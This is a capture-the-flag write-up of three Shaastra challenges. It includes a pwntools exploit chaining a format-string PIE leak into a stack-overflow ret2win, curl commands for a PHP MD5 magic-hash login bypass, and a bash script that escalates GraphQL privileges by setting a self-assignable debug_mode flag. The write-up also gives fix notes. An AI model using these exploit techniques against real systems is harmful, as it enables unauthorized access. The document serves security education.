# Shaastra CTF — Writeups

> Event: Shaastra (IIT Madras) — CTF
> Challenges covered:
>
> | # | Category | Challenge | Points | Solves |
> |---|----------|-----------|--------|--------|
> | 1 | pwn      | DYnasty          | 332 | 6 |
> | 2 | web      | Php Login        | 131 | — |
> | 3 | web      | Aetherion Dynamics| 269 | — |
>
> All three were solved remotely against the live services during the event.

---

## 1. pwn/DYnasty — 332 points, 6 solves

**Summary:** No-source ret2win on a PIE binary. The "gatekeeper" leaks its own return address through a format-string bug; with the PIE base recovered, a partial overwrite steers `vuln()`'s return into the win function `p()`, which runs `system("cat D_A_flag.txt")`.

**Target:** `nc 34.100.195.217 5000`

### 1.1 Reconnaissance

The binary is a small C++ program (`dynan.cpp`), not stripped:

```
$ file DYnasty
DYnasty: ELF 64-bit LSB pie executable, x86-64, dynamically linked,
not stripped
```

Interesting symbols:

```
$ nm DYnasty | grep -E ' T '
0000000000001169 T _Z2pfv        # p()
000000000000117f T _Z4vulnv       # vuln()
0000000000001203 T main
```

Imports include `system@plt` — a classic sign of a built-in win function.

### 1.2 Disassembly

```asm
_Z2pfv:                                  ; p()
    lea  rax, [rip+0xe90]               ; "cat D_A_flag.txt"
    mov  rdi, rax
    call system@plt                     ; <-- the "vault"

_Z4vulnv:                                ; vuln()
    push rbp
    mov  rbp, rsp
    sub  rsp, 0x40                      ; 64-byte stack buffer
    lea  rax, [rbp-0x40]
    ...
    call printf@plt                     ; "Enter input: "
    lea  rax, [rbp-0x40]
    lea  rdx, [rip+...]                 ; "%s"
    call __isoc23_scanf@plt             ; scanf("%s", buf)   -- 1st read
    lea  rax, [rbp-0x40]
    mov  rdi, rax
    call printf@plt                     ; printf(buf)        -- FORMAT STRING
    ...
    lea  rax, [rbp-0x40]
    lea  rdx, [rip+...]                 ; "%s"
    call __isoc23_scanf@plt             ; scanf("%s", buf)   -- 2nd read
    leave
    ret

main:
    call vuln()
```

Three facts fall out of this:

1. **Format string bug** — the first input is echoed via `printf(buf)` instead of `printf("%s", buf)`.
2. **Stack overflow** — both `scanf("%s")` calls write unbounded data into the 64-byte buffer at `rbp-0x40`. Saved rbp is at `buf+0x38`, the return address at `buf+0x40` (offset 72).
3. **No stack canary** (no `__stack_chk_fail` import) and no `system` argument trickery needed — `p()` already has the right command string.

### 1.3 Defeating PIE — the leak

At the `printf(buf)` call, `rsp == rbp-0x40 == buf`. For a varargs `printf`:

- positions 1–6 come from the argument registers (`rdi` holds `buf` itself);
- position 7 onward walk the stack upward from `rsp`, i.e. `buf`, `buf+8`, …

So:

| Stack slot | Content | printf position |
|---|---|---|
| `buf+0x38` (offset 56) | saved rbp | `%14$p` |
| `buf+0x40` (offset 64) | **return address into `main` (`base+0x120c`)** | `%15$p` |

The first scanf already overwrote `buf` with our format string, so we simply send `%15$p` and read the leaked code pointer:

```
Enter input: %15$p
0x5e56418b520c            <- base + 0x120c
```

PIE base = leak − `0x120c` (verified page-aligned, `base & 0xfff == 0`).

### 1.4 Building the payload

The second `scanf("%s")` is the overflow vehicle:

- 72 bytes of padding (64 buf + 8 saved rbp);
- then the target: `p()`, at binary offset `0x1169`.

Two subtleties:

**6-byte partial overwrite.** `scanf("%s")` appends a NUL after our input, so sending the low 6 bytes of the address lets that NUL land on byte 6 — which must be `0` anyway (`0x116a`-style addresses are `< 2^48`). The top two bytes of the original return address are already zero. We also assert no `0x00/0x20/0x09-0x0d` bytes inside the 6 address bytes, since `%s` stops at whitespace.

**Stack alignment for `system()`.** Returning straight to `p()`'s entry (`push rbp`) leaves `rsp ≡ 8 (mod 16)` at the `system()` call, which trips glibc's `movaps` alignment requirement in many builds. Returning to `p()+1` = `0x116a` (skipping the `push rbp`) keeps `rsp` 16-byte aligned — this detail decided crash vs. flag.

### 1.5 Exploit

```python
#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'

P_OFF   = 0x116a   # p()+1  (skip 'push rbp' -> keep 16-byte alignment)
RET_OFF = 0x120c   # vuln's return address offset (leak target)

io = remote('34.100.195.217', 5000)

# 1) format-string leak of the return address
io.recvuntil(b'Enter input: ')
io.sendline(b'%15$p')
base = int(io.recvline().strip(), 16) - RET_OFF
log.success('PIE base: %#x', base)
assert base & 0xfff == 0

# 2) stack overflow -> ret2win (6-byte partial overwrite)
io.recvuntil(b'Enter input again: ')
io.sendline(b'A' * 72 + p64(base + P_OFF)[:6])

print(io.recvall(timeout=5))     # p() -> system("cat D_A_flag.txt")
```

(For local testing, run the binary under a PTY — its stdio is pipe-buffered.)

### 1.6 Flag

```
Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}
```

The flag name says it all: *"the north remembers every return address"* — the return slot on the stack was both the leak and the target.

---

## 2. web/Php Login — 131 points

**Summary:** A password-only PHP login whose status banner brags `ENCRYPTION: MD5 (DEPRECATED)`. The check uses PHP's loose comparison (`==`), so any input whose MD5 digest looks like scientific-notation `0e...` compares equal to the stored `0e...` hash — a classic magic-hash authentication bypass.

**Target:** `http://34.100.195.217:8084`

### 2.1 Reconnaissance

The landing page is a single-password form ("SHAASTRA LEGACY VAULT — Authentication Node v0.9.4") plus a debug panel:

```html
<!-- Dev Note: The system hash is currently set to figure it out. Need to update to bcrypt soon. -->
SYSTEM STATUS: ONLINE | ENCRYPTION: MD5 (DEPRECATED)
```

"Encryption is MD5" + a promise to "update to bcrypt soon" is the challenge author spelling out *magic hash* — the loosely-typed PHP equality trap.

A wrong password just returns "Access Denied! Incorrect password." — no hash displayed, no source available. Common backup/source paths (`robots.txt`, `index.php.bak`, `.git/`, `.env`, `source.zip`, …) all 404.

### 2.2 Fingerprinting the comparison

Sending the password as an array (`password[]=test`) crashes the application and leaks the exact code path:

```
$ curl -s -X POST -d 'password[]=test' http://34.100.195.217:8084/
Fatal error: Uncaught TypeError: md5(): Argument #1 ($string) must be of type string,
array given in /var/www/html/index.php:14
Stack trace:
#0 /var/www/html/index.php(14): md5(Array)
```

This confirms the backend is effectively `md5($_POST['password']) == $stored_hash` — the input is fed straight into `md5()`. With `==` (loose comparison) in play, the digest comparison is type-juggled.

### 2.3 The vulnerability — PHP loose comparison of `0e` hashes

In PHP, two numeric-looking strings compare with `==` after numeric conversion. If **both** strings parse as scientific notation (`0e1234` = 0 × 10^1234 = 0), they are "equal" — regardless of the exponent digits.

So if the stored hash is *any* all-digit `0e...` digest, every input whose own MD5 is also an all-digit `0e...` digest passes the check. The canonical "magic" inputs are:

| Input | md5(input) |
|---|---|
| `240610708` | `0e462097431906509019142286026702` |
| `QNKCDZO`   | `0e830400451993494058024219903391` |
| `aabg7XSs`  | `0e087386482ac0c5e2b895e0f7a9f683` |

### 2.4 Exploit

```
$ curl -s -X POST --data-urlencode 'password=240610708' \
       http://34.100.195.217:8084/ | grep -o 'Shaastra{[^}]*}'
```

Response body:

```html
<div class="alert alert-success rounded-0" role="alert">
    Access Granted! Welcome back. Flag: Shaastra{w0w_u_g03_y03r_a45w3r}
</div>
```

### 2.5 Flag

```
Shaastra{w0w_u_g03_y03r_a45w3r}
```

**Fix notes:** use `===` / `hash_equals()` for digest comparison (constant-time, strict-type), and retire MD5 — the dev note's "bcrypt soon" was one release too late.

---

## 3. web/Aetherion Dynamics — 269 points

**Summary:** A Flask/GraphQL "internal API" for new hires. GraphQL introspection was left enabled, revealing a `promoteToManager` mutation gated by *manager role **or** debug mode* — and a self-service `updateMetadata` mutation whose whitelist of allowed keys includes `debug_mode`. Flipping your own debug flag (carried in the Flask session cookie) satisfies the gate and unlocks the flag query.

**Target:** `http://34.100.195.217:8083`

### 3.1 Reconnaissance

The site is a static marketing page ("Aetherion Dynamics — Infrastructure Beyond Limits") served by Flask:

```
Server: Werkzeug/2.2.3 Python/3.10.22
Set-Cookie: session=eyJfcGVybWFuZW50Ijp0cnVlfQ...   # {"_permanent":true}
```

Directory brute-forcing on the obvious names (`/api`, `/login`, `/dashboard`, `/admin`, source/backup files, `.git/`, …) returned uniform 404s — except one endpoint:

```
$ curl -i http://34.100.195.217:8083/graphql
HTTP/1.1 400 BAD REQUEST      <-- exists, just malformed request
```

A GraphQL API — "not every developer cleaned up after themselves."

(Side quest, dead end: the session cookie was well-formed itsdangerous data, so the Flask `SECRET_KEY` was a tempting crack target; a themed + top-10k wordlist run (~50k candidates) found nothing. The real bug was elsewhere.)

### 3.2 Introspection — the whole schema, for free

`__schema` introspection was fully enabled:

```
$ curl -s -X POST http://34.100.195.217:8083/graphql \
       -H 'Content-Type: application/json' \
       -d '{"query":"{ __schema { queryType { fields { name description } } } }"}'
```

Recovered attack surface:

```
type Query {
  me: String                    "View your current status"
  companySecret: String         "Read the Flag (Requires MANAGER role)"
  debugSqlQuery(query: String)  "[DEV ONLY] Execute raw SQL"
  internalLogViewer(date: String, file: String)
  adminPanelConfig(token: String)
  serverTime / listActiveSessions(filter) / systemVersion
}

type Mutation {
  updateMetadata(metadataJson: String!)
  promoteToManager
  resetPassword(email)
  uploadAvatar
  legacyLogin
}
```

### 3.3 Enumerating the gates, as a lowly employee

Anonymous GraphQL queries run as `guest_employee`:

```json
{"data":{"me":"User: guest_employee | Role: EMPLOYEE | Metadata: {\"theme\": \"light\", \"notifications\": true}"}}
```

The obvious escalation is blocked:

```json
{"errors":[{"message":"Unauthorized: You must be a Manager or in Debug Mode."}]}
{"query":"mutation { promoteToManager { newRole } }"}
```

Note the gate wording: **"a Manager OR in Debug Mode"** — two conditions, only one of which is actually checked hard.

Trying to smuggle a role through `updateMetadata` reveals the whitelist:

```json
{"errors":[{"message":"Invalid Config Key: 'role'. Allowed keys are:
 ['theme', 'notifications', 'debug_mode']"}]}
```

`role` is rejected — but **`debug_mode` is an allowed self-service key**, and "Debug Mode" is exactly the second branch of the promote gate.

### 3.4 The catch — state lives in the session

The first attempt silently "worked" but did nothing:

```json
{"data":{"updateMetadata":{"ok":true}}}
{"data":{"me":"... Metadata: {\"theme\": \"light\", \"notifications\": true}"}}
                      ^^^ debug_mode absent
```

Because metadata is persisted in the **Flask session**, each curl without cookies was writing into a fresh session. The exploit must carry the session cookie across all three mutations/queries (cookie jar).

### 3.5 Exploit — debug_mode → promote → flag

```bash
#!/usr/bin/env bash
BASE=http://34.100.195.217:8083
JAR=/tmp/aetherion.jar
gq() { curl -s -b "$JAR" -c "$JAR" -X POST $BASE/graphql \
       -H 'Content-Type: application/json' -d "$1"; echo; }

curl -s -c "$JAR" -o /dev/null $BASE/                # establish session

gq '{"query":"mutation { updateMetadata(metadataJson: \"{\\\"debug_mode\\\": true}\") { ok } }"}'
# {"data":{"updateMetadata":{"ok":true}}}

gq '{"query":"{ me }"}'
# "User: guest_employee | Role: EMPLOYEE | Metadata: {\"debug_mode\": true}"

gq '{"query":"mutation { promoteToManager { newRole } }"}'
# {"data":{"promoteToManager":{"newRole":"MANAGER"}}}

gq '{"query":"{ companySecret }"}'
```

Final response:

```json
{"data":{"companySecret":"Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}"}}
```

### 3.6 Flag

```
Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}
```

**Fix notes:** disable introspection in production (e.g. `graphql-server` introspection off / `graphene` + `graphql-query-depth-limiting`), never let users self-assign security-relevant metadata (`debug_mode` is a role in disguise), and require a single authoritative authorization check per field — "manager **or** debug" is two gates bolted together, and only one was welded shut.

---

## Appendix — solution artifacts

| Artifact | Purpose |
|---|---|
| `scripts/exploit.py` | DYnasty format-string leak + ret2win (local & remote) |
| `scripts/crack_secret.py` | (dead-end) Flask secret brute-force attempt |
| `download/flag.txt` | DYnasty flag |
| `download/flag_php_login.txt` | Php Login flag |
| `download/flag_aetherion.txt` | Aetherion Dynamics flag |
